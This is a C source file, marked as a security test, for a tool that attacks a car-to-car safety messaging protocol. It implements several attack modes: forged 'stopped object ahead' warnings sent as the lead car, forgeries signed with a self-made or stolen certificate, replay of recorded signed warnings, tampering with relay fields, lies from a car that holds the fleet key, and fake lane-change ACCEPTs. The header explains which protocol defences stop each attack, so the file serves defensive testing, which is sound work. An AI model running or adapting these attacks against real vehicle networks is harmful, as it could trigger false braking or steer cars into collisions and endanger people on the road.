/* relay_spoof: SECURITY TEST ONLY. A hacked car or roadside device attacking Relay.
 *
 * It listens to the raw radio (/dev/radio), bypassing relayd, and learns the current
 * rotating id of the lead car (the one whose beacon lists nobody ahead of it).
 *
 *   relay_spoof DELAY_S          FORGE: after DELAY_S seconds, send made-up "stopped
 *                                object 15 m ahead" safety messages in the lead car's
 *                                name, every 100 ms for 2 s, with a guessed signature.
 *   relay_spoof -c DIR DELAY_S   FORGE WITH A KEY PAIR: the same, against cars that use per-vehicle
 *                                certificates (relayd -c). The forgeries are properly signed
 *                                with the private key and certificate in DIR: a certificate
 *                                the attacker made itself (no authority signed it), or a real
 *                                car's own, used to speak under the lead car's id.
 *   relay_spoof -w FILE          RECORD: save the first genuine signed hazard warning heard.
 *   relay_spoof -p FILE DELAY_S  REPLAY: after DELAY_S seconds, re-broadcast that recorded
 *                                warning (its signature is genuine) as if the lead car
 *                                were passing it on, every 100 ms for 2 s.
 *
 *   relay_spoof -t DELAY_S       TAMPER: after DELAY_S seconds, for 3 s, re-send every
 *                                genuine message heard at once, with the fields each car
 *                                fills in on the way changed (gaps, distance along the
 *                                chain, cars counted), keeping the genuine signatures.
 *   relay_spoof -l DELAY_S       LIE: a hacked car that HOLDS the fleet key (root on a real
 *                                car): after DELAY_S seconds, for 2 s, it sends signed
 *                                "stopped object 15 m ahead of me" warnings through its own
 *                                relayd, on an empty road. Signing cannot stop this; the
 *                                cars behind must catch it with their own sensors.
 *   relay_spoof -a DELAY_S       FAKE ACCEPT: a hacked car with the key answers every lane-
 *                                change REQUEST it hears with a signed ACCEPT ("I am making
 *                                room") and does nothing. A requester that trusted ACCEPT
 *                                would steer into the car beside it.
 *
 * Without the fleet key it cannot sign a new message, so forgeries are dropped by cars
 * running relayd -k. A replayed message carries a valid signature, but the signed send
 * time gives it away as old, so it is dropped too. Without signing, cars brake.
 * A tampered copy keeps the originator's signature, which does not cover the fields cars
 * fill in on the way; the hop tag (relayd -k without -O) does, so it is dropped as well.
 */
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#include "carlink.h"
#include "relay.h"
#include "relay_api.h"
#include "relay_cert.h"

#include <errno.h>
/* a hacked car with the key: fake ACCEPTs to every lane-change request */
static int fake_accept(double delay) {
    relay_t *r = relay_open();
    if (!r || relay_subscribe(r, RELAY_T_MANOEUVRE, RELAY_T_MANOEUVRE) != 0) { perror("relay_spoof: /dev/relay"); return 1; }
    uint64_t start = car_now_ns() + (uint64_t)(delay * 1e9);
    unsigned sent = 0;
    struct relay_msg m;
    for (int i = 0; i < 600; i++) {                      /* at most 60 s */
        if (relay_recv(r, &m, 100) < (ssize_t)sizeof(struct relay_manoeuvre)) continue;
        struct relay_manoeuvre q;
        memcpy(&q, m.payload, sizeof q);
        if (q.op != MNV_REQUEST || car_now_ns() < start) continue;
        struct relay_manoeuvre a = { .op = MNV_ACCEPT, .what = MNV_ACT_SLOW_DOWN, .from_lane = q.from_lane,
                                     .to_lane = q.to_lane, .nonce = q.nonce, .speed_cms = q.speed_cms };
        if (relay_send_manoeuvre(r, &a) == 0 && ++sent == 1)
            printf("relay_spoof: FAKE ACCEPT: answering lane-change requests with 'making room' and doing nothing\n");
    }
    printf("relay_spoof: sent %u fake accepts\n", sent);
    return 0;
}

/* a hacked car with the key: lie through this car's own relayd */
static int lie(double delay) {
    relay_t *r = relay_open();
    if (!r) { perror("relay_spoof: /dev/relay"); return 1; }
    usleep((useconds_t)(delay * 1e6));
    struct relay_hazard hz = { .kind = HAZARD_STOPPED_OBJECT, .severity = SEVERITY_DANGER, .gap_dm = 150,
                               .closing_cms = 2220, .origin_speed_cms = 2220, .lanes_blocked = 1 };
    unsigned sent = 0;
    for (int i = 0; i < 20; i++) {
        if (relay_send_hazard(r, &hz) == 0) sent++;
        if (sent == 1) printf("relay_spoof: LYING: signed 'stopped object 15 m ahead' warnings from this car\n");
        usleep(100000);
    }
    printf("relay_spoof: lied %u times (signed with the real key)\n", sent);
    return 0;
}

int main(int argc, char **argv) {
    const char *record = NULL, *replay = NULL;
    double tamper = -1;
    int opt, have_key = 0;
    static struct relay_identity forger;
    while ((opt = getopt(argc, argv, "w:p:t:l:a:c:")) != -1) {
        if (opt == 'w') record = optarg;
        else if (opt == 'c') {
            char why[300];
            if (relay_identity_load(&forger, optarg, why, sizeof why) != 0) { fprintf(stderr, "relay_spoof: %s\n", why); return 1; }
            have_key = 1;
        }
        else if (opt == 'p') replay = optarg;
        else if (opt == 't') tamper = atof(optarg);
        else if (opt == 'l') { setvbuf(stdout, NULL, _IOLBF, 0); return lie(atof(optarg)); }
        else if (opt == 'a') { setvbuf(stdout, NULL, _IOLBF, 0); return fake_accept(atof(optarg)); }
        else { fprintf(stderr, "usage: relay_spoof [-w FILE | -p FILE | -t DELAY_S | -l DELAY_S | -c DIR] [DELAY_S]\n"); return 1; }
    }
    double delay = optind < argc ? atof(argv[optind]) : 3.0;
    setvbuf(stdout, NULL, _IOLBF, 0);

    uint8_t saved[RELAY_FRAME_MAX];
    size_t saved_len = 0;
    if (replay) {
        FILE *f = fopen(replay, "rb");
        if (!f || (saved_len = fread(saved, 1, sizeof saved, f)) < sizeof(struct relay_env)) {
            fprintf(stderr, "relay_spoof: no recording in %s\n", replay); return 1;
        }
        fclose(f);
    }

    int fd = open(CAR_DEV_RADIO, O_RDWR | O_NONBLOCK);
    if (fd == -1) { perror("relay_spoof: /dev/radio"); return 1; }
    uint64_t attack_at = car_now_ns() + (uint64_t)(delay * 1e9);
    uint64_t tamper_at = tamper >= 0 ? car_now_ns() + (uint64_t)(tamper * 1e9) : 0;
    unsigned tampered = 0;
    uint32_t lead = 0;
    struct relay_env lead_env;
    static struct car_radio_frame f;
    unsigned sent = 0;
    for (;;) {
        ssize_t n;
        while ((n = read(fd, &f, sizeof f)) > 0) {
            struct relay_env e;
            if (f.len < sizeof e) continue;
            memcpy(&e, f.payload, sizeof e);
            if (e.magic != RELAY_MAGIC) continue;
            uint64_t tn = car_now_ns();
            if (tamper_at && tn >= tamper_at && tn < tamper_at + 3000000000ull) {
                /* same message, same signatures; only the fields cars fill in are changed:
                 * a beacon "sees nobody behind" (breaks who-is-ahead matching), a hazard
                 * looks 80 m further away and as if passed on by this lead car */
                if (e.type == RELAY_T_BEACON) e.gap_behind_dm = RELAY_GAP_NONE, e.gap_ahead_dm = RELAY_GAP_NONE;
                else { e.hops++; e.chain_dm = 800; e.chain_cars = 0; if (lead) e.sender = lead; }
                memcpy(f.payload, &e, sizeof e);
                if (write(fd, f.payload, f.len) > 0 && ++tampered == 1)
                    printf("relay_spoof: TAMPERING: re-sending genuine messages with changed fields\n");
                continue;
            }
            if (e.type == RELAY_T_BEACON && !e.hops) {                 /* who is in front? */
                uint8_t nahead = f.payload[sizeof e];                 /* relay_beacon.n */
                if (nahead == 0 && e.gap_behind_dm > 0) { lead = e.origin; lead_env = e; }
            } else if (record && e.type == RELAY_T_HAZARD && (e.flags & RELAY_ENV_SIGNED)) {
                FILE *out = fopen(record, "wb");
                if (out) { fwrite(f.payload, 1, f.len, out); fclose(out); }
                printf("relay_spoof: recorded a genuine signed warning (sent at %u ms)\n", e.time_ms);
                record = NULL;
            }
        }
        if (n == 0 || (n == -1 && errno != EAGAIN && errno != EINTR)) break;   /* run over */
        uint64_t now = car_now_ns();
        if (tamper_at) { usleep(1000); continue; }       /* tamperer: react to every frame fast */
        if (!record && !replay && optind >= argc) { usleep(100000); continue; }  /* recorder done */
        if (now >= attack_at && lead && now < attack_at + 2000000000ull && (replay || optind < argc)) {
            uint8_t frame[RELAY_FRAME_MAX];
            size_t len;
            if (replay) {
                /* genuine signed message; only the unsigned relay fields are changed, so it
                 * looks like the lead car passing it on from just ahead of itself */
                struct relay_env e;
                memcpy(frame, saved, saved_len);
                memcpy(&e, frame, sizeof e);
                e.sender = lead; e.hops = 1; e.chain_dm = 0; e.chain_cars = 0;
                e.gap_ahead_dm = lead_env.gap_ahead_dm; e.gap_behind_dm = lead_env.gap_behind_dm;
                memcpy(frame, &e, sizeof e);
                len = saved_len;
            } else {
                struct relay_env e = lead_env;                       /* pretend to be the lead car */
                e.urgency = RELAY_SAFETY; e.type = RELAY_T_HAZARD; e.maker = 0;
                e.msg_id = 0x7f000000u + sent; e.sender = lead; e.hops = 0; e.hop_limit = 8;
                e.len = sizeof(struct relay_hazard); e.age_us = 0; e.chain_dm = 0; e.chain_cars = 0;
                e.flags = RELAY_ENV_SIGNED;                          /* claims to be signed ... */
                struct relay_hazard hz = { .kind = HAZARD_STOPPED_OBJECT, .severity = SEVERITY_DANGER, .gap_dm = 150,
                                           .closing_cms = 2200, .origin_speed_cms = 2200, .lanes_blocked = 1 };
                memcpy(frame, &e, sizeof e);
                memcpy(frame + sizeof e, &hz, sizeof hz);
                memset(frame + sizeof e + sizeof hz, 0xA5, RELAY_TAG_LEN);   /* ... with a guessed tag */
                len = sizeof e + sizeof hz + RELAY_TAG_LEN;
                if (have_key) {
                    /* a correctly built certificate frame: the originator's signature over the
                     * parts no relay changes, the certificate, then the transmitter's signature
                     * over the whole frame (the same key: it claims to be the originator) */
                    uint8_t buf[3 + RELAY_FRAME_MAX];
                    struct relay_env c = e;
                    e.flags = RELAY_ENV_SIGNED | RELAY_ENV_CERT | RELAY_ENV_HOPSIG;
                    memcpy(frame, &e, sizeof e);
                    c = e; c.sender = 0; c.hops = 0; c.age_us = 0; c.gap_ahead_dm = 0; c.gap_behind_dm = 0;
                    c.speed_cms = 0; c.chain_dm = 0; c.chain_cars = 0; c.flags = 0;
                    memcpy(buf, &c, sizeof c); memcpy(buf + sizeof c, &hz, sizeof hz);
                    len = sizeof e + sizeof hz;
                    relay_sign(&forger, buf, sizeof c + sizeof hz, frame + len);
                    memcpy(frame + len + RELAY_SIG_LEN, &forger.cert, RELAY_CERT_LEN);
                    len += RELAY_SIG_LEN + RELAY_CERT_LEN;
                    memcpy(buf, "hop", 3); memcpy(buf + 3, frame, len);
                    relay_sign(&forger, buf, 3 + len, frame + len);
                    len += RELAY_SIG_LEN;
                }
            }
            if (write(fd, frame, len) > 0) sent++;
            if (sent == 1) printf("relay_spoof: %s hazard warnings as lead car %08x\n",
                                  replay ? "replaying recorded" : "forging", lead);
        }
        usleep(100000);
    }
    if (tamper_at) printf("relay_spoof: tampered with %u messages\n", tampered);
    if (replay || optind < argc)
        printf("relay_spoof: %s %u warnings (lead car id %08x)\n", replay ? "replayed" : "forged", sent, lead);
    return 0;
}
